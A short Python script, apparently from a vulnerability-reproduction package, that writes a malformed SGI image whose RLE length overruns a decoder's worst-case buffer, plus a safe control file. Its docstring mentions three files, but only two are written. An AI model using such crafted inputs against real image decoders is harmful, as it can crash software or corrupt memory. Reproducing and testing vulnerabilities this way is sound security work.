#!/usr/bin/env python3
"""Emit the three crafted SGI files used by run.sh.

Header: 2-byte big-endian magic, storage=RLE, bpc=1, dimension=2, xsize=4,
ysize=1, zsize=1.  The single RLE offset-table entry declares a compressed
line of `length` bytes; the first data byte is 0 (RLE terminator) and the
rest are chosen 0x44 bytes.  Attack length=1024 exceeds WORSTCOMPR(4)=10;
safe length=10 fits the pinned worst-case buffer exactly.
"""
from pathlib import Path
import struct

ROOT = Path(__file__).resolve().parent.parent / "evidence"


def make(name: str, length: int) -> None:
    header = bytearray(512)
    header[0:2] = struct.pack(">H", 0x01DA)
    header[2] = 1          # STORAGE_RLE
    header[3] = 1          # bpc
    header[4:6] = struct.pack(">H", 2)
    header[6:8] = struct.pack(">H", 4)
    header[8:10] = struct.pack(">H", 1)
    header[10:12] = struct.pack(">H", 1)
    header[12:16] = struct.pack(">i", 0)
    header[16:20] = struct.pack(">i", 255)
    data_offset = 512 + 2 * 4
    table = struct.pack(">ii", data_offset, length)
    data = bytes([0]) + bytes([0x44]) * (length - 1)
    out = ROOT / name
    out.write_bytes(header + table + data)
    print(f"{name}: length={length} bytes={len(header + table + data)}")


make("attack.sgi", 1024)
make("safe.sgi", 10)
